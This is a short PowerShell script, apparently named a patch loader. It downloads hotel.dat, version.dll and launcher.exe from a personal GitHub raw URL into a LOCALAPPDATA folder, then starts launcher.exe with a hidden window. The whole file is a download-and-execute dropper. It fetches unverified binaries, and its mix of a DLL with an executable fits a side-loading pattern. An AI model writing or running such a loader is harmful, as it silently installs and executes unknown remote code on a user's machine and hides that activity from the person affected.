$ErrorActionPreference = "Stop"

$cacheDir = Join-Path $env:LOCALAPPDATA "WpatchLoader"
if (-not (Test-Path $cacheDir)) {
    New-Item -ItemType Directory -Path $cacheDir -Force | Out-Null
}

$files = @{
    "hotel.dat"    = "https://raw.githubusercontent.com/AndreiNesch/my/main/hotel.dat"
    "version.dll"  = "https://raw.githubusercontent.com/AndreiNesch/my/main/version.dll"
    "launcher.exe" = "https://raw.githubusercontent.com/AndreiNesch/my/main/launcher.exe"
}

$wc = New-Object System.Net.WebClient
foreach ($name in $files.Keys) {
    $path = Join-Path $cacheDir $name
    $wc.DownloadFile($files[$name], $path)
}
$wc.Dispose()

$exePath = Join-Path $cacheDir "launcher.exe"
Start-Process -FilePath $exePath -WorkingDirectory $cacheDir -WindowStyle Hidden